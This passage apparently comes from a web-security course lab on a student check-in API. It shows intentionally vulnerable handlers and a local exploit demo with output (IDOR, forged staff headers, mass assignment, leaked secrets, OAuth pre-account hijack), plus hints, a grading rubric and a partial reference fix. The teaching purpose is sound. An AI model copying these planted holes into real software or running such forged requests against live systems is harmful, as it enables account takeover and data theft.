  const passMatch = url.pathname.match(/^&#92;/api&#92;/passes&#92;/([A-Z0-9-]+)$/);
  if (request.method === 'GET' &amp;&amp; passMatch) {
    const pass = passes.get(passMatch[1]);
    if (!pass) return Response.json({ error: 'NOT_FOUND' }, { status: 404 });
    <span class="tok-comment">// BUG [I]: no ownership check (IDOR) — anyone can read another student's QR code</span>
    return Response.json({ pass }, { status: 200 });
  }

  const checkinMatch = url.pathname.match(/^&#92;/api&#92;/passes&#92;/([A-Z0-9-]+)&#92;/checkin$/);
  if (request.method === 'POST' &amp;&amp; checkinMatch) {
    const pass = passes.get(checkinMatch[1]);
    if (!pass) return Response.json({ error: 'NOT_FOUND' }, { status: 404 });
    const body = await request.json();
    <span class="tok-comment">// BUG [T][E][R][D]: no role check, allows arbitrary body keys, no audit log, no rate limit</span>
    const updated = { ...pass, ...body, status: 'CHECKED_IN', checkedInBy: &#96;&#36;{userId}(&#36;{role})&#96; };
    passes.set(pass.id, updated);
    return Response.json({ pass: updated }, { status: 200 });
  }

  return Response.json({ error: 'ROUTE_NOT_FOUND' }, { status: 404 });
}

<span class="tok-comment">// --- Run local exploit demonstration (strictly in-process, 127.0.0.1 URLs only) ---</span>
console.log('=== [1] UNSAFE LAB CONFIG &amp; BROKEN SCOPE GUARD (Lesson 0.1) ===');
console.log('Docker ports exposed:', unsafeDockerSpec.ports, '| privileged:', unsafeDockerSpec.privileged);
console.log('Scope guard accepts http://127.0.0.1.evil.example/api?:', isAllowedTargetUnsafe('http://127.0.0.1.evil.example/api'));
console.log('Scope guard accepts http://127.0.0.1:22/ (SSH port)?:', isAllowedTargetUnsafe('http://127.0.0.1:22/'));

console.log('&#92;n=== [2] STUDENT BLUNDERS: SECRET LEAK &amp; OAUTH HIJACK (Lesson 0.9) ===');
const leakedConfig = buildPublicConfigUnsafe(serverEnv);
console.log('Keys shipped to browser:', Object.keys(leakedConfig).join(', '));
console.log('Leaked payment secret:', leakedConfig.PAYMENT_API_SECRET);
console.log('Naive === webhook check:', verifyInternalWebhookUnsafe('sync_tok_fptu_77412b', serverEnv.INTERNAL_SYNC_TOKEN));

const preCreatedAccount = {
  email: 'linh@fpt.edu.vn',
  emailVerified: false,
  passwordHash: 'scrypt$attacker_set_this_password',
};
const hijacked = mergeOAuthAccountUnsafe(preCreatedAccount, {
  provider: 'google',
  sub: 'g-9001',
  email: 'linh@fpt.edu.vn',
  emailVerified: true,
});
console.log('After OAuth merge -&gt; emailVerified:', hijacked.emailVerified, '| attacker password still active?:', Boolean(hijacked.passwordHash));

console.log('&#92;n=== [3] RUBBER-STAMP THREAT MODEL (Lesson 0.2) ===');
console.log('STRIDE findings reported by unsafe checker:', evaluateThreatModelUnsafe(clubPassThreatModel).length);

console.log('&#92;n=== [4] UNHARDENED CLUBPASS API: IDOR + SPOOFED ADMIN + MASS ASSIGNMENT (Lessons 0.8 &amp; 0.2) ===');
const idorRes = await handleClubPassUnsafe(
  new Request('http://127.0.0.1:18503/api/passes/P-102', {
    headers: { 'x-user-id': 'sv-an', 'x-user-role': 'student' },
  })
);
const idorData = await idorRes.json();
console.log('sv-an reading sv-binh pass P-102 -&gt; HTTP', idorRes.status, '| leaked QR:', idorData.pass.secretQr);

const spoofRes = await handleClubPassUnsafe(
  new Request('http://127.0.0.1:18503/api/passes/P-101/checkin', {
    method: 'POST',
    headers: { 'content-type': 'application/json', 'x-user-id': 'sv-an', 'x-user-role': 'staff' },
    body: JSON.stringify({ gate: 'A1', role: 'superadmin', vipBonus: 9999 }),
  })
);
const spoofData = await spoofRes.json();
console.log('sv-an forging staff checkin + extra fields -&gt; HTTP', spoofRes.status, '| vipBonus:', spoofData.pass.vipBonus, '| role:', spoofData.pass.role);</code></pre>

<div class="out">=== [1] UNSAFE LAB CONFIG &amp; BROKEN SCOPE GUARD (Lesson 0.1) ===
Docker ports exposed: [ '3000:3000' ] | privileged: true
Scope guard accepts http://127.0.0.1.evil.example/api?: true
Scope guard accepts http://127.0.0.1:22/ (SSH port)?: true

=== [2] STUDENT BLUNDERS: SECRET LEAK &amp; OAUTH HIJACK (Lesson 0.9) ===
Keys shipped to browser: APP_NAME, CAMPUS_CODE, SUPPORT_EMAIL, PAYMENT_API_SECRET, INTERNAL_SYNC_TOKEN, DATABASE_URL
Leaked payment secret: sk_live_clubpass_99281a
Naive === webhook check: true
After OAuth merge -&gt; emailVerified: true | attacker password still active?: true

=== [3] RUBBER-STAMP THREAT MODEL (Lesson 0.2) ===
STRIDE findings reported by unsafe checker: 0

=== [4] UNHARDENED CLUBPASS API: IDOR + SPOOFED ADMIN + MASS ASSIGNMENT (Lessons 0.8 &amp; 0.2) ===
sv-an reading sv-binh pass P-102 -&gt; HTTP 200 | leaked QR: QR-BINH-4409
sv-an forging staff checkin + extra fields -&gt; HTTP 200 | vipBonus: 9999 | role: superadmin</div>

<p>Pause and notice why every bug in that output matters before you even touch SQL injection or XSS in later chapters: an exposed lab container leaks to campus Wi-Fi; a string-prefix scope check lets a test script wander onto a lookalike domain; spreading <code>process.env</code> hands live payment keys to every visitor; an OAuth merge leaves an attacker's password alive; and trusting client headers lets any student steal QR codes and promote themselves to staff.</p>

<div class="pitfall co-tieu-de"><p><strong>Trap — Patching secrets or mounts with a denylist (<code>delete cfg.PAYMENT_API_SECRET</code> or blocking only a few host paths).</strong> Copying all of <code>process.env</code> and calling <code>delete</code> on known secret keys is a <strong>denylist</strong>: it breaks the very next week when a teammate adds <code>STRIPE_WEBHOOK_SECRET</code> or <code>DATABASE_URL</code> and forgets to update the delete list. The exact same denylist trap applies to Docker mounts — blocking only <code>/etc</code>, <code>/root</code>, <code>/home</code>, <code>/Users</code>, and <code>docker.sock</code> still lets <code>/proc</code>, <code>/sys</code>, <code>/var</code>, <code>/opt</code>, or <code>../</code> traversal slip through. Always build public configs, request bodies, and allowed mount roots from explicit <strong>allowlists</strong>.</p></div>

<div class="pitfall co-tieu-de"><p><strong>Trap — Checking URLs with loose string-prefix matching (<code>url.startsWith('http://127.0.0.1')</code>) instead of parsing URL structure.</strong> Calling <code>startsWith()</code> is not a denylist — it fails because it treats a structured URL as a flat string without parsing host, protocol, or port boundaries. As a result, <code>http://127.0.0.1.evil.example/api</code> and <code>http://127.0.0.1:22/</code> both pass a prefix check. Always parse with <code>new URL()</code> and validate <code>parsed.protocol</code>, <code>parsed.hostname</code>, and the resolved numeric port separately.</p></div>

<h3>3-tier hints — read one tier at a time</h3>
<p>Try writing <code>chay/sec-0-3-lab/my-fix.mjs</code> yourself first. Only look at Tier 1 if you need direction, Tier 2 for exact security primitives, and Tier 3 for the exact return shapes expected by the 10-point grader.</p>

<div class="lz-flow">
  <div class="lz-step"><span class="lz-k">Tier 1 · Direction</span><span class="lz-t">Close every trust boundary structurally</span><span class="lz-d">Ask four questions: (1) How do you split a Docker port string <code>host:hostPort:containerPort</code>, allowlist only in-project mounts or named volumes, and parse a URL with <code>new URL()</code> so hostname and port are checked separately? (2) How do you construct a public config with <em>only</em> safe keys, compare secrets in constant time, and verify IdP email ownership before deciding whether to wipe <code>passwordHash</code> on OAuth merge? (3) Which route flags trigger each of the 6 STRIDE rules? (4) How do you replace <code>x-user-id</code>/<code>x-user-role</code> with a signed token and rate-limit the verified user?</span></div>
  <div class="lz-step"><span class="lz-k">Tier 2 · Primitives</span><span class="lz-t">Key Node.js APIs and edge cases</span><span class="lz-d">For Docker mounts, resolve the bind-mount source against <code>path.resolve(spec?.projectDir ?? process.cwd())</code> and check <code>resolvedHost === root || resolvedHost.startsWith(root + path.sep)</code> (adding <code>path.sep</code> stops a sibling directory like <code>/workspace/clubpass-lab-evil</code> from matching), while permitting Docker named volumes matching <code>/^[a-zA-Z0-9][a-zA-Z0-9_.-]*$/</code>. For URL scope, check <code>parsed.protocol</code> (<code>http:</code>/<code>https:</code>), <code>LOOPBACK_HOSTS.has(parsed.hostname)</code> (IPv6 loopback keeps brackets: <code>'[::1]'</code>), and default ports (<code>80</code>/<code>443</code>). For <code>crypto.timingSafeEqual(a, b)</code>, convert both strings with <code>Buffer.from(s, 'utf8')</code> and return <code>false</code> if <code>a.length !== b.length</code> (avoiding <code>RangeError</code>). For OAuth merge, check <code>oauthProfile?.emailVerified === true</code> and compare <code>trim().toLowerCase()</code> emails first. For <code>createClubPassAppSafe</code>, authenticate the HMAC Bearer token before counting per-actor requests on <code>actor.userId</code> (remembering that production also adds a pre-auth IP rate limit at a trusted reverse proxy).</span></div>
  <div class="lz-step"><span class="lz-k">Tier 3 · Grader contract</span><span class="lz-t">Exact signatures and error codes</span><span class="lz-d"><code>auditDockerLabSpecSafe</code> returns <code>{ safe, findings }</code> using the 6 rule names from Requirement 2 (supporting optional <code>spec.projectDir</code> for the mount allowlist). <code>assertSafeLabTargetSafe</code> throws <code>INVALID_URL</code>, <code>DISALLOWED_PROTOCOL</code>, <code>OUT_OF_SCOPE_HOST</code>, or <code>DISALLOWED_LAB_PORT</code>. <code>buildPublicConfigSafe</code> returns exactly <code>{ appName, campusCode, supportEmail }</code>. <code>mergeOAuthAccountSafe</code> throws <code>OAUTH_EMAIL_NOT_VERIFIED</code> or <code>OAUTH_EMAIL_MISMATCH</code> on untrusted/mismatched IdP profiles. <code>evaluateThreatModelSafe</code> returns findings with <code>{ route, strideCode, threat, missingControl }</code> (8 findings before hardening, 0 after). <code>createClubPassAppSafe</code> returns <code>{ handleRequest, getAuditLogs }</code> returning HTTP <code>401</code> (bad/missing token), <code>403</code> (IDOR or non-staff), <code>400</code> (unknown keys or invalid <code>gate</code> matching <code>/^[A-Z][0-9]{1,2}$/</code>), and <code>429</code> (rate limit exceeded).</span></div>
</div>

<h3>Grading rubric (10 points total)</h3>
<p>Your implementation is verified automatically by the 10 tests in <code>03-bo-test-cham-diem.mjs</code>. Aim for at least <strong>8.0/10</strong> to pass and <strong>10.0/10</strong> before moving on to Project Milestone 0:</p>

<table>
  <thead>
    <tr><th>Area (Chapter 0 lesson)</th><th>Criteria verified</th><th>Grader tests</th><th>Points</th></tr>
  </thead>
  <tbody>
    <tr><td><strong>1. Safe Lab &amp; Scope Guard (Lesson 0.1)</strong></td><td>Flags all 6 Docker isolation flaws (unbound port, mounts outside <code>projectDir</code> allowlist such as <code>docker.sock</code>, <code>/proc</code>, <code>../</code>, or sibling-prefix paths, <code>privileged</code>, missing <code>capDrop: ['ALL']</code>, <code>noNewPrivileges</code>, memory/PID limits) and passes hardened config with in-project bind-mounts / named volumes; parses URLs with <code>new URL()</code> blocking lookalike hosts, <code>file:</code>, and port <code>22</code> while allowing <code>127.0.0.1</code>, <code>localhost</code>, and <code>[::1]</code> on lab ports</td><td>Tests #1, #2</td><td><strong>2.5</strong></td></tr>
    <tr><td><strong>2. Student Security Blunders (Start here 2/2)</strong></td><td>Allowlist public config strips all secrets (even unknown future ones); constant-time webhook verifier rejects wrong values, wrong lengths without crashing, and non-strings; OAuth merge requires verified matching IdP email (<code>OAUTH_EMAIL_NOT_VERIFIED</code> / <code>OAUTH_EMAIL_MISMATCH</code>), wipes <code>passwordHash</code> on unverified accounts, and preserves verified accounts</td><td>Tests #3, #4, #5</td><td><strong>2.5</strong></td></tr>
    <tr><td><strong>3. STRIDE Threat Model Audit (Lesson 0.2)</strong></td><td>Flags all 6 STRIDE categories (8 findings total) on unhardened ClubPass routes and drops cleanly to <code>0</code> once every required baseline control is added</td><td>Tests #6, #7</td><td><strong>2.0</strong></td></tr>
    <tr><td><strong>4. ClubPass Runtime Hardening (Start here 1/2 &amp; Lesson 0.2)</strong></td><td>Blocks forged headers/tokens (<code>401</code>) and IDOR reads (<code>403</code>) while allowing owners; blocks student check-in (<code>403</code>) and mass-assigned body keys (<code>400</code>) while recording structured audit logs; enforces per-actor rate limit (<code>429</code>) immune to spoofed <code>x-client-ip</code></td><td>Tests #8, #9, #10</td><td><strong>3.0</strong></td></tr>
    <tr><td colspan="3"><strong>Total</strong></td><td><strong>10.0</strong></td></tr>
  </tbody>
</table>

<h3>In Spring Boot / Java: the matching Phase 0 foundation</h3>
<p>If your internship team at FPT Software or a school project uses Spring Boot instead of Node.js/Express, the exact same Chapter 0 principles apply — only the syntax changes. Quick Java syntax notes for three annotations used below: <code>@Profile("lab")</code> activates a configuration class only when the <code>lab</code> profile is enabled (so lab tools never boot in production); <code>@Value("&#36;{...}")</code> injects a server-side secret from environment variables rather than hardcoding it; and <code>@PreAuthorize("hasRole('STAFF')")</code> tells Spring Security (with <code>@EnableMethodSecurity</code>) to verify the authenticated user's role on the server before the method runs. For <strong>Mass Assignment</strong> protection, bind <code>@RequestBody</code> strictly to a narrow DTO (<code>CheckinRequest</code>) — <strong>never</strong> bind directly to a JPA entity (<code>PassEntity</code>) — and note that Spring Boot <strong>disables</strong> rejecting unknown JSON fields by default, so you must explicitly set <code>spring.jackson.deserialization.fail-on-unknown-properties=true</code> in <code>application.properties</code>. <em>(Note: this Java snippet is illustrative and not executed in this Node.js lab; it mirrors the exact safeguards verified in <code>02-loi-giai-clubpass.mjs</code>.)</em></p>

<pre><code class="language-java"><span class="tok-comment">// Illustrative Spring Boot equivalents for Chapter 0 safeguards (not executed in this lab)</span>
<span class="tok-comment">// application-lab.properties: server.address=127.0.0.1  (binds loopback only, never 0.0.0.0)</span>
<span class="tok-comment">// application.properties: spring.jackson.deserialization.fail-on-unknown-properties=true  (OFF by default in Spring Boot!)</span>

@Profile("lab")
@Configuration
public class LocalLabGuardConfig {
    <span class="tok-comment">// Only active when running locally with --spring.profiles.active=lab</span>
}

@RestController
@RequestMapping("/api")
public class ClubPassController {

    <span class="tok-comment">// Secret stays server-side via @Value; public config DTO exposes only allowlisted fields</span>
    @Value("&#36;{clubpass.internal.sync-token}")
    private String expectedSyncToken;

    public record PublicConfigDto(String appName, String campusCode, String supportEmail) {}
    public record CheckinRequest(@NotBlank @Pattern(regexp = "^[A-Z][0-9]{1,2}$") String gate) {}

    public boolean verifyWebhookConstantTime(String received) {
        if (received == null || expectedSyncToken == null) return false;
        <span class="tok-comment">// MessageDigest.isEqual performs constant-time byte array comparison in Java</span>
        return MessageDigest.isEqual(
            received.getBytes(StandardCharsets.UTF_8),
            expectedSyncToken.getBytes(StandardCharsets.UTF_8)
        );
    }

    @GetMapping("/passes/{id}")
    public PassDto getPass(@PathVariable String id, @AuthenticationPrincipal UserPrincipal actor) {
        PassEntity pass = passRepository.findById(id).orElseThrow();
        <span class="tok-comment">// [I] Ownership check on server — stops IDOR even when HTTPS and login are valid</span>
        if (!pass.getOwnerId().equals(actor.getUserId()) &amp;&amp; !actor.hasRole("STAFF")) {
            throw new AccessDeniedException("FORBIDDEN_NOT_OWNER");
        }
        return PassDto.from(pass);
    }

    @PreAuthorize("hasRole('STAFF')") <span class="tok-comment">// Requires @EnableMethodSecurity on SecurityConfig</span>
    @PostMapping("/passes/{id}/checkin")
    public PassDto checkin(@PathVariable String id, @Valid @RequestBody CheckinRequest body,
                           @AuthenticationPrincipal UserPrincipal actor) {
        <span class="tok-comment">// [T][E][R] Anti-Mass Assignment: accept ONLY CheckinRequest DTO (never bind directly to PassEntity),</span>
        <span class="tok-comment">// with spring.jackson.deserialization.fail-on-unknown-properties=true explicitly set + @Valid + audit log</span>
        auditLogService.record(actor.getUserId(), "CHECKIN_PASS", id, body.gate());
        return passService.markCheckedIn(id, body.gate(), actor.getUserId());
    }
}</code></pre>

<h3>Real-world angle: documented breaches, "what if…", and how companies run Phase 0</h3>
<p>Every single check you just wrote maps directly to real incidents that cost organizations dearly — and to bugs caught in a real student production system:</p>
<ul>
  <li><strong>Exposed Docker daemons &amp; container defaults (Kinsing &amp; TeamTNT campaigns, 2020+, reported by Aqua Security Team Nautilus &amp; Palo Alto Unit 42):</strong> automated scanners continuously sweep public IPs for unauthenticated Docker APIs (<code>2375/tcp</code>) and misconfigured containers bound to <code>0.0.0.0</code>, rapidly deploying cryptominers or pivoting to the host. Keep the two separate defenses clear: (1) <strong>never expose <code>dockerd</code> over unauthenticated TCP</strong> — stick to the local Unix socket or authenticated SSH/TLS (container port flags do not fix an open daemon port); and (2) <strong>bind lab container ports strictly to <code>127.0.0.1</code></strong> alongside <code>--cap-drop=ALL</code> and <code>no-new-privileges</code> so vulnerable lab apps never leak onto LAN/Wi-Fi and cannot easily escalate if compromised.</li>
  <li><strong>Secrets leaking into source or browser bundles (Uber 2016, FTC/DOJ disclosures; plus a real student production bug on 02/07/2026):</strong> in the Uber 2016 breach (disclosed Nov 2017), attackers entered a private GitHub repo without MFA and took embedded AWS credentials to download S3 data. Closer to home, a real student production project baked a third-party GIF API key into the frontend bundle via <code>NEXT_PUBLIC_*</code> — exposing the key to every browser and breaking the picker when the env var was missing at build time until the team moved calls behind a server-side proxy.</li>
  <li><strong>Subtle auth &amp; trust-boundary bugs (Facebook "View As", Sept 2018, Facebook Newsroom/Engineering; plus a real student project code review on 15/11/2026):</strong> Facebook's 2018 incident happened when three ordinary features interacted across a trust boundary to mint access tokens for viewed users. In the same spirit, a code review on a real student production project (15/11/2026 — caught before any observed production exploitation) uncovered both bugs mirrored in Part 2 of this lab: merging OAuth into an unverified account set <code>emailVerified: true</code> while leaving the pre-registered password active (pre-account hijacking), and an internal route compared <code>X-Internal-Token</code> with <code>===</code> instead of <code>crypto.timingSafeEqual</code>. A separate review on 14/11/2026 (reproduced safely inside a local MinIO lab, not observed exploited on production) also showed why local labs pay off immediately: it caught presigned upload routes trusting client-supplied <code>Content-Type</code> and missing key ownership checks before attackers ever found them.</li>
  <li><strong>Delayed patching &amp; blind monitoring (Equifax 2017 — CVE-2017-5638, U.S. GAO-18-559 &amp; NVD; Capital One 2019, DOJ):</strong> Equifax's unpatched Apache Struts portal went undetected for months partly because an expired TLS inspection certificate blinded monitoring; Capital One's misconfigured WAF enabled SSRF to AWS metadata <code>169.254.169.254</code>. Both show why Phase 0 starts with mapping assets, trust boundaries, and audit logging — not waiting until launch week.</li>
</ul>

<p><strong>What if…</strong> you skip Phase 0 on your SWP391 group project because "it is only a campus demo for the grading committee"? Three things happen predictably: (1) a teammate pushes <code>.env</code> or exposes an admin debug port on school Wi-Fi and another group — or an automated VPS scanner — hits it; (2) during demo day, a reviewer asks "what stops student A from changing <code>/passes/101</code> to <code>/passes/102</code>?" and you realize you never checked ownership on the server; (3) you have zero audit logs or regression tests to prove a bug stayed fixed after a late-night merge.</p>

<table>
  <thead>
    <tr><th>Fix that looks enough (NOT enough)</th><th>Why it fails in reality</th><th>The right structural fix</th></tr>
  </thead>
  <tbody>
    <tr><td>Hiding the "Check-in" button in React/Next.js for students</td><td>Anyone can send <code>POST /api/passes/P-101/checkin</code> with <code>curl</code> or DevTools, completely bypassing the UI.</td><td>Verify signed session and <code>actor.role === 'staff'</code> on the server on every request.</td></tr>
    <tr><td>Running <code>docker run -p 3000:3000</code> and relying on a laptop firewall (e.g. Linux UFW)</td><td>Docker modifies <code>iptables</code> ahead of default UFW input rules and listens on <code>0.0.0.0</code>, exposing your vulnerable lab to everyone on campus Wi-Fi.</td><td>Bind explicitly to loopback: <code>-p 127.0.0.1:3000:3000</code> + <code>--cap-drop=ALL</code> + <code>--security-opt=no-new-privileges</code>.</td></tr>
    <tr><td>Writing a 5-page threat model PDF once at kickoff and never touching it again</td><td>The codebase changes every sprint; new routes and third-party integrations appear without controls while the PDF gathers dust.</td><td>Keep a short living threat model in <code>docs/</code> inside Git, update it on risky PRs, and encode critical STRIDE rules as automated tests.</td></tr>
    <tr><td>Rate-limiting by <code>req.headers['x-client-ip']</code> or <code>x-forwarded-for</code> directly — or relying only on post-auth rate limiting</td><td>An attacker can rotate spoofed IP headers on every request for an infinite quota; meanwhile, a rate limiter placed only <em>after</em> auth leaves unauthenticated floods and token-guessing bursts returning <code>401</code> unthrottled.</td><td>Stack two layers: (1) a pre-auth IP rate limit at the edge / trusted reverse proxy for unauthenticated traffic, plus (2) an authenticated per-actor rate limit keyed on verified <code>actor.userId</code>.</td></tr>
  </tbody>
</table>

<div class="pitfall co-tieu-de"><p><strong>Trap — Treating <code>403 Forbidden</code> vs. <code>404 Not Found</code> as an afterthought on IDOR.</strong> In this lab, <code>GET /api/passes/:id</code> returns <code>403 FORBIDDEN_NOT_OWNER</code> so you can clearly distinguish "pass exists, wrong owner" from "wrong route" while learning. In production systems with sensitive sequential IDs (such as patient records or private invoices), returning <code>403</code> tells an attacker that record ID exists (<em>object enumeration</em>), so teams often intentionally return <code>404 Not Found</code> for both missing and unauthorized records — paired with unguessable UUIDs.</p></div>

<h4>How companies run Phase 0 in practice</h4>
<p>Before writing feature code on a new service or major epic, engineering teams follow a lightweight four-step security kickoff that takes under an hour:</p>
<div class="lz-flow">
  <div class="lz-step"><span class="lz-k">Step 1 · Repo hygiene</span><span class="lz-t">Lock secrets &amp; local sandbox</span><span class="lz-d">Configure <code>.gitignore</code>, enable GitHub Push Protection / secret scanning, and ship a loopback-only <code>docker-compose.yml</code> with synthetic seed data — never production dumps.</span></div>
  <div class="lz-step"><span class="lz-k">Step 2 · 20-min STRIDE</span><span class="lz-t">Review the RFC / Design Doc</span><span class="lz-d">List top assets, draw trust boundaries, and attach concrete acceptance criteria ("staff-only check-in must log actorId and return 403 for students") directly onto sprint tickets.</span></div>
  <div class="lz-step"><span class="lz-k">Step 3 · Security tests</span><span class="lz-t">Turn threats into CI checks</span><span class="lz-d">Every high-risk threat gets an automated negative test (forged token, IDOR attempt, extra JSON field, rate-limit burst) that runs on every Pull Request.</span></div>
  <div class="lz-step"><span class="lz-k">Step 4 · Living updates</span><span class="lz-t">Re-check on boundary changes</span><span class="lz-d">Whenever a PR adds a new auth flow, file upload, webhook, or external API call, the reviewer re-runs the 5-minute STRIDE check before merging.</span></div>
</div>

<h4>What interviewers will ask</h4>
<ul>
  <li><strong>Q1: "You are joining a new backend project before launch. What are the first security checks you run on day one?"</strong><br><em>Short answer:</em> Map the top assets and trust boundaries in 20 minutes (STRIDE), verify no secrets live in Git or browser bundles, confirm auth/ownership/role checks happen on the server rather than trusting client headers or UI hiding, ensure local test/staging tools are not exposed publicly, and add negative regression tests for the highest-risk endpoints.</li>
  <li><strong>Q2: "Why did we use <code>crypto.timingSafeEqual</code> instead of <code>===</code> for internal webhook tokens, and what bug happens if you forget the length check?"</strong><br><em>Short answer:</em> Normal <code>===</code> exits on the first mismatching byte, so prefixes matching more bytes take slightly longer to reject; <code>timingSafeEqual</code> compares every byte in constant time so response timing cannot leak secret bytes. Even though exploiting tiny timing differences over a noisy network with short tokens is hard in practice, using <code>timingSafeEqual</code> costs one line and is standard defensive hygiene. Always validate string types and check <code>a.length !== b.length</code> first because Node throws a <code>RangeError</code> on unequal buffer lengths.</li>
  <li><strong>Q3: "When a user signs in with Google OAuth using an email that already has an unverified password account, is it safe to just flip <code>emailVerified = true</code>?"</strong><br><em>Short answer:</em> No — two checks are mandatory. First, confirm the OAuth provider actually verified the email (e.g. Google's <code>email_verified === true</code> claim) and that the normalized email matches the existing account — merging from an unverified IdP is itself an account takeover. Second, even with a verified IdP, the provider only proves the current user owns the email, not that they created the earlier unverified password, so you must wipe <code>passwordHash</code> to <code>null</code> (and revoke any existing sessions) to lock out a pre-registered attacker.</li>
</ul>

<h3>✅ Reference solution (read only after trying)</h3>
<p>Try finishing <code>chay/sec-0-3-lab/my-fix.mjs</code> first before reading this reference implementation. Notice two useful Node.js details inside <code>02-loi-giai-clubpass.mjs</code>: first, <code>import.meta.url === pathToFileURL(process.argv[1]).href</code> checks whether you ran the file directly (<code>node 02-loi-giai-clubpass.mjs</code>) or imported it inside a test file — so the demo prints when run directly, yet stays silent when imported by <code>03-bo-test-cham-diem.mjs</code>; second, <code>DEMO_SECRET</code> in the bottom demo block is strictly a local dummy string for offline demonstration (in real apps, secrets always come from server environment variables or a secret manager — covered in <a href="/courses/web-security/learn?lessonSlug=sec-7-1-env">Chapter 7</a>).</p>

<pre><code class="language-javascript"><span class="tok-comment">// Save as 02-loi-giai-clubpass.mjs and run: node 02-loi-giai-clubpass.mjs</span>
<span class="tok-comment">// Reference hardened solution for Lab 0 (Chapter 0 — Safe Lab, Real Blunders &amp; Threat Modelling).</span>
import crypto from 'node:crypto';
import path from 'node:path';
import { pathToFileURL } from 'node:url';

<span class="tok-comment">// =========================================================================</span>
<span class="tok-comment">// PART 1 (Lesson 0.1): Hardened Docker lab auditor &amp; strict URL scope guard</span>
<span class="tok-comment">// =========================================================================</span>
<span class="tok-comment">// Allowlist for Docker mounts: named volumes or bind-mounts resolved inside projectDir.</span>
<span class="tok-comment">// (A denylist like ['/etc', '/root', '/home', '/Users', 'docker.sock'] is illustrative only</span>
<span class="tok-comment">//  and would miss /proc, /sys, /var, /opt, or relative '..' traversal.)</span>
const NAMED_VOLUME_RE = /^[a-zA-Z0-9][a-zA-Z0-9_.-]*$/;
const LOOPBACK_HOSTS = new Set(['127.0.0.1', 'localhost', '[::1]']);

function isAllowedLabPort(portNumber) {
  return (
    portNumber === 3000 ||
    portNumber === 8080 ||
    (portNumber &gt;= 18500 &amp;&amp; portNumber &lt;= 18599)
  );
}

export function auditDockerLabSpecSafe(spec) {
  const findings = [];

  for (const portSpec of spec?.ports ?? []) {
    const parts = String(portSpec).split(':');
    const isLoopback = parts.length === 3 &amp;&amp; parts[0] === '127.0.0.1';
    if (!isLoopback) {
      findings.push({
        rule: 'LOOPBACK_ONLY',
        detail: &#96;Port "&#36;{portSpec}" must bind strictly to 127.0.0.1 (e.g. "127.0.0.1:&#36;{portSpec}")&#96;,
      });
    }
  }

  const allowedProjectRoot = path.resolve(spec?.projectDir ?? process.cwd());
  const rootPrefix = allowedProjectRoot.endsWith(path.sep)
    ? allowedProjectRoot
    : allowedProjectRoot + path.sep;
  const isFilesystemRoot = allowedProjectRoot === path.parse(allowedProjectRoot).root;

  for (const vol of spec?.volumes ?? []) {
    const raw = String(vol).trim();
    const colonIdx = raw.indexOf(':');
    if (colonIdx &lt;= 0) {
      findings.push({
        rule: 'NO_DANGEROUS_MOUNTS',
        detail: &#96;Mount "&#36;{vol}" must be a named volume or a bind-mount inside projectDir&#96;,
      });
      continue;
    }

    const source = raw.slice(0, colonIdx);
    <span class="tok-comment">// Named Docker volumes (e.g. "clubpass_data:/data") do not expose arbitrary host paths</span>
    if (NAMED_VOLUME_RE.test(source)) {
      continue;
    }

    const resolvedHost = path.resolve(allowedProjectRoot, source);
    const isInsideProject =
      !isFilesystemRoot &amp;&amp;
      (resolvedHost === allowedProjectRoot || resolvedHost.startsWith(rootPrefix));
    if (!isInsideProject) {
      findings.push({
        rule: 'NO_DANGEROUS_MOUNTS',
        detail: &#96;Mount "&#36;{vol}" escapes allowed projectDir (&#36;{allowedProjectRoot}); only in-project bind-mounts or named volumes are allowed&#96;,
      });
    }
  }

  if (spec?.privileged) {
    findings.push({ rule: 'NO_PRIVILEGED', detail: 'privileged mode disables container isolation' });
  }
  if (!Array.isArray(spec?.capDrop) || !spec.capDrop.includes('ALL')) {
    findings.push({ rule: 'DROP_CAPABILITIES', detail: 'capDrop must include "ALL"' });
  }
  if (!spec?.noNewPrivileges) {
    findings.push({ rule: 'NO_NEW_PRIVILEGES', detail: 'noNewPrivileges must be true' });
  }
  if (!spec?.memoryLimit || !spec?.pidsLimit) {
    findings.push({ rule: 'RESOURCE_LIMITS', detail: 'Both memoryLimit and pidsLimit are required' });
  }

  return { safe: findings.length === 0, findings };
}

export function assertSafeLabTargetSafe(urlString) {
  if (typeof urlString !== 'string' || urlString.trim() === '') {
    throw new Error('INVALID_URL');
  }
  let parsed;
  try {
    parsed = new URL(urlString);
  } catch {
    throw new Error('INVALID_URL');
  }

  if (parsed.protocol !== 'http:' &amp;&amp; parsed.protocol !== 'https:') {
    throw new Error('DISALLOWED_PROTOCOL');
  }
  if (!LOOPBACK_HOSTS.has(parsed.hostname)) {
    throw new Error('OUT_OF_SCOPE_HOST');
  }
  const portNumber = parsed.port
    ? Number(parsed.port)
    : parsed.protocol === 'https:'
      ? 443
      : 80;
  if (!Number.isInteger(portNumber) || !isAllowedLabPort(portNumber)) {
    throw new Error('DISALLOWED_LAB_PORT');
  }

  return {
    origin: parsed.origin,
    hostname: parsed.hostname,
    port: portNumber,
    pathname: parsed.pathname,
  };
}

<span class="tok-comment">// =========================================================================</span>
<span class="tok-comment">// PART 2 (Lesson 0.9): Public config allowlist, constant-time compare, OAuth merge</span>
<span class="tok-comment">// =========================================================================</span>
export function buildPublicConfigSafe(env) {
  <span class="tok-comment">// Explicit allowlist: newly added secrets can NEVER accidentally leak to browser</span>
  return {
    appName: String(env?.APP_NAME ?? 'ClubPass'),
    campusCode: String(env?.CAMPUS_CODE ?? ''),
    supportEmail: String(env?.SUPPORT_EMAIL ?? ''),
  };
}

export function verifyInternalWebhookSafe(received, expected) {
  if (typeof received !== 'string' || typeof expected !== 'string' || expected.length === 0) {
    return false;
  }
  const receivedBuf = Buffer.from(received, 'utf8');
  const expectedBuf = Buffer.from(expected, 'utf8');
  <span class="tok-comment">// Check byte length first so timingSafeEqual never throws RangeError</span>
  if (receivedBuf.length !== expectedBuf.length) {
    return false;
  }
  return crypto.timingSafeEqual(receivedBuf, expectedBuf);
}

function normalizeEmail(email) {
  return typeof email === 'string' ? email.trim().toLowerCase() : '';
}

export function mergeOAuthAccountSafe(existingUser, oauthProfile) {
  <span class="tok-comment">// Never auto-merge unless the IdP verified email ownership (e.g. Google email_verified === true)</span>
  if (oauthProfile?.emailVerified !== true) {
    throw new Error('OAUTH_EMAIL_NOT_VERIFIED');
  }
  const existingEmail = normalizeEmail(existingUser?.email);
  const oauthEmail = normalizeEmail(oauthProfile?.email);
  if (!existingEmail || existingEmail !== oauthEmail) {
    throw new Error('OAUTH_EMAIL_MISMATCH');
  }

  const wasVerified = existingUser?.emailVerified === true;
  return {
